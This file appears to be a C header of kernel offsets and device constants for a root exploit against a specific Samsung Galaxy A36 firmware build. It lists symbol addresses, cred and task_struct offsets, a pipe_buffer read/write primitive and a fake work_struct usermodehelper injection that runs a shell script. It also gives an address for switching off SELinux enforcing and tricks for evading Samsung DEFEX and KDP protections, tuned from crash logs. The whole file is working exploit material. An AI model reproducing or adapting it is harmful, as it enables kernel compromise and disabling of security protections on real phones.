/*
 * offsets_a366e.h -- kernel offsets and per-device constants for the
 * CVE-2026-98260 payload on the Samsung Galaxy A36 5G (SM-A366E).
 *
 * Device: Samsung SM-A366E (a36xq), Snapdragon 6 Gen 3
 * Build : A366EXXUCDZIF (One UI 8.x / Android 17)
 * Kernel: 6.6.118-android15-8-34442516-user-abA366EXXUCDZIF-4k
 * Page  : 4 KB, VA_BITS=39, KASLR on
 *
 * Derived from the exact boot.img kernel Image:
 *   - link-time symbols from the reconstructed kallsyms (.symtab)
 *   - struct sizes/offsets from the embedded BTF
 *   - allocation call sites from the disassembly of do_timer_create,
 *     dup_task_struct and prepare_creds
 *
 * The exploit path used by the app is "umhpipe" (pipe_buffer r/w -> fake
 * work_struct -> usermodehelper -> ksud late-load).  The fake-cred fields
 * below are kept in sync with the 6.6 cred layout as well, but the app
 * does not use the timer "fake" stage on this target yet.
 */
#ifndef OFFSETS_A366E_H
#define OFFSETS_A366E_H

#define PAGE 4096UL

/* do_timer_create+..., return address of the kmem_cache_alloc_noprof call
 * in do_timer_create (verified: BL @0xffffffc080196590, site +4). */
#define STATIC_TIMER_SITE 0xffffffc080196594ULL
#define TIMER_SITE_LOW21 0x196594ULL
/* sizeof(struct k_itimer); posix_timers_cache has no HWCACHE_ALIGN. */
#define TIMER_ALLOC 0x108ULL

/* cred_jar: sizeof(struct cred) and the 64-byte-aligned object size. */
#define CRED_REQ 0xb8ULL
#define CRED_ALLOC 0xc0ULL

/* selinux_state.enforcing is at +0 on 6.6; initialized is at +1. */
#define SELINUX_STATE_STATIC 0xffffffc08254c5d8ULL
#define PANIC_ON_WARN_STATIC 0xffffffc0822eae08ULL
/*
 * Samsung DEFEX feature mask.  0xffffffc0817de7dc was located from
 * defex_get_features(), but it lives in .data..ro_after_init
 * (__start_ro_after_init 0xffffffc0817dac58 .. __end_ro_after_init
 * 0xffffffc081804ba0), i.e. it is read-only after boot.  Writing it from
 * the pipe primitive oopses in __arch_copy_from_user (confirmed by the
 * 2026-12-06 crash), so it must NOT be written.  Kept here only as a
 * documented address.
 */
#define DEFEX_FEATURES_STATIC 0xffffffc0817de7dcULL
/* KMI of this kernel's embedded late-load module (6.6-android15). */
#define KSU_KMI "android15-6.6"
/*
 * A366E: ksud must be executed under a KDP-safe system path (direct
 * /data exec is SIGKILLed) but NOT as logcat: DEFEX's immutable-root
 * rules flag logcat's /data writes.  Use a tiny helper (mntexec) that
 * unshares a private mount namespace, makes the tree rprivate (so the
 * bind mount cannot leak into the global namespace like the logcat one
 * did), bind-mounts ksud over /system/bin/init (a name DEFEX/init rules
 * allow) and execs it.  logcat remains as a fallback.
 */
#define KSU_INIT_BIND_FIRST 1
/* The UMH script uses mntexec instead of its own unshare+bind mount. */
#define UMH_USE_MNTEXEC 1
/* This build leaves a stale timer node; exiting warns in
 * timerqueue_del and panics when panic_on_warn is armed.  Park after a
 * successful injection instead of returning (A366E-only behaviour). */
#define UMH_PARK_AFTER_SUCCESS 1
/* Keep panic_on_warn=0 until the next boot (A366E-only). */
#define KEEP_PANIC_ON_WARN_OFF 1
/*
 * A missed first plant triggers repair_zombie()+retry; on this build the
 * repaired timer rb-tree still oopses in rb_next (dropbox 2026-12-06
 * 14:38, PC=rb_next+0x24).  Park on a miss instead: the stale node stays
 * behind an unreaped zombie, and a hard reset is the clean way out.
 * One plant attempt per boot, but no kernel panic on a miss.
 */
#define PLANT_PARK_ON_MISS 1
#define SELINUX_ENFORCE_ZAP (SELINUX_STATE_STATIC - 7ULL)

/* workqueue UMH injection (same field layout as 6.1 except dfl_pwq). */
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc0822eae60ULL
#define UMH_EXEC_WORK_STATIC 0xffffffc0800d1898ULL
#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

/*
 * subprocess_info on this build (BTF): work(0x30) complete(0x30)
 * path(0x38) argv(0x40) envp(0x48) wait(0x50) retval(0x54)
 * init(0x58) cleanup(0x60) data(0x68), size 0x70.  The raw offsets used
 * by timer.c match this layout.
 */
struct umh_completion
{
    unsigned done;
    unsigned pad0;
    unsigned lock;
    unsigned pad1;
    unsigned long long next;
    unsigned long long prev;
};
struct umh_kernel_data
{
    struct umh_completion completion; /* 32 */
    char path[256];
    char arg[16];
    char uid[16];
    unsigned long long argv[4];
    unsigned long long envp[1];
};
struct umh_subprocess_info
{
    unsigned char work[0x30]; /* work_struct: data/entry/func + 0x10 pad */
    unsigned long long complete; /* 0x30 */
    unsigned long long path;     /* 0x38 */
    unsigned long long argv;     /* 0x40 */
    unsigned long long envp;     /* 0x48 */
    int wait;                    /* 0x50 */
    int retval;                  /* 0x54 */
    unsigned long long init;     /* 0x58 */
    unsigned long long cleanup;  /* 0x60 */
    unsigned long long data;     /* 0x68 */
};
#define ROOT_UMH_WORK_OFF 0x100
#define ROOT_UMH_DATA_OFF 0x800
#define ROOT_UMH_PWQ_OFF 0xa00
#define ROOT_UMH_PATH "/system/bin/sh"
#define ROOT_UMH_ARG "/data/local/tmp/samtimer/umh_action.sh"

/* Samsung DEFEX creds_fast_hash (exists on this build). */
#define CREDS_FAST_HASH_STATIC 0xffffffc0825d0bf0ULL

/* 6.6 cred layout: usage(8) uid@0x8 ... securebits@0x28. */
#define CRED_UID_OFF 0x8ULL
#define CRED_SECUREBITS_OFF 0x28ULL
/* Only SELinux asks for a cred blob; task_security_struct.osid is at 0. */
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U
#define FULLCAP 0x1ffffffffffULL

#define ROOT_USER_STATIC 0xffffffc08230f2a0ULL
#define INIT_USER_NS_STATIC 0xffffffc08230f010ULL
#define INIT_UCOUNTS_STATIC 0xffffffc082310cb8ULL
#define INIT_GROUPS_STATIC 0xffffffc082310800ULL

/* task_struct::cred, dup_task_struct()'s kmem_cache_alloc_node site. */
#define OFF_TASK_CRED 0x820ULL
#define TASK_ALLOC_LOW21 0xacbf8ULL
#define TASK_ALLOC_BYTES 0x12c0ULL
#define CRED_SITE_STATIC 0xffffffc0800e47f0ULL
#define TASK_SITE_STATIC 0xffffffc0800acbf8ULL

/* task->posix_cputimers bases[0..2].tqhead.rb_root.rb_leftmost. */
#define OFF_TQ_LEFTMOST_0 0x788ULL
#define OFF_TQ_LEFTMOST_1 0x7a0ULL
#define OFF_TQ_LEFTMOST_2 0x7b8ULL

/* task_struct::loginuid (sessionid is at +4). */
#define OFF_TASK_LOGINUID 0x8e0ULL

/* pipe_buffer r/w primitive. */
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc08124e808ULL
/* linux_banner is a stable .rodata string; comparing it at a candidate
 * physical base identifies the image load address without dereferencing
 * any heap pointer. */
#define LINUX_BANNER_STATIC 0xffffffc081461da0ULL
/*
 * The board has both a low DRAM window (marker pages were seen around
 * pfn 0xc0019, ~3 GiB) and a high window (pfn ~0x8ee060, ~38 GiB).  The
 * A366W profile's 0xa8000000 load is the first candidate; the rest cover
 * neighbouring low bases and the high-base variants.  linux_banner is
 * compared at each one, so a wrong candidate is rejected without following
 * any heap pointer.
 */
#define KERNEL_PHYS_HIGH_CANDIDATES \
    0xa8000000ULL, 0x88000000ULL, 0xa0000000ULL, 0x90000000ULL, \
    0xb0000000ULL, 0x98000000ULL, 0xb8000000ULL, 0xc0000000ULL, \
    0xc8000000ULL, 0xd0000000ULL, 0xd8000000ULL, 0xe0000000ULL, \
    0x8a8000000ULL, 0x8a0000000ULL, 0x880000000ULL, 0x8c0000000ULL
#define VMEMMAP_BASE 0xfffffffe00000000ULL
#define MEMSTART_ADDR 0x80000000ULL
#define STRUCT_PAGE_SIZE 0x40ULL
#define PIPE_INFO_BUF_OFF 0xa8ULL
#define PIPE_BUF_FAKE_OFF 0x28ULL

/* Kernel-image layout (Qualcomm a36xq): link base 0xffffffc080000000. */
#define KERNEL_VA_BASE 0xffffffc080000000ULL
/* Primary candidate validated first; the dry run falls through the list.
 * On this Qualcomm platform the bootloader load address is fixed; the KASLR
 * slide is virtual-only, so it must NOT be added to the physical base. */
#define KERNEL_PHYS_LOAD 0xa8000000ULL
#define KERNEL_PHYS_USES_SLIDE 0
#define KERNEL_PHYS_CANDIDATES \
    0xa8000000ULL, 0x80000000ULL, 0xa0000000ULL, 0x88000000ULL, \
    0x90000000ULL, 0xb0000000ULL

#define POOL_NR_WORKERS_OFF 0x38
#define POOL_NR_IDLE_OFF 0x3c

#endif /* OFFSETS_A366E_H */
